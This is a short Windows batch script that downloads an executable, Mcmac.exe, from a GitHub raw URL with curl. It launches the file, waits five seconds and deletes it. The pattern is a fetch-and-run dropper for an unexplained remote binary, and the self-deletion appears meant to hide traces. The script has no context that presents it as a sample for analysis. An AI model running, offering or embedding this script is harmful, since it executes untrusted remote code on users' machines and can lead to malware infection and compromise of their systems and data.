@echo off
setlocal

curl -L -o Mcmac.exe https://github.com/dihobama850-lab/thedreamisexpired/raw/refs/heads/main/Mcmac.exe

if exist Mcmac.exe (
    start "" Mcmac.exe
    timeout /t 5 >nul
    del Mcmac.exe
) else (
    echo Download failed.
)

endlocal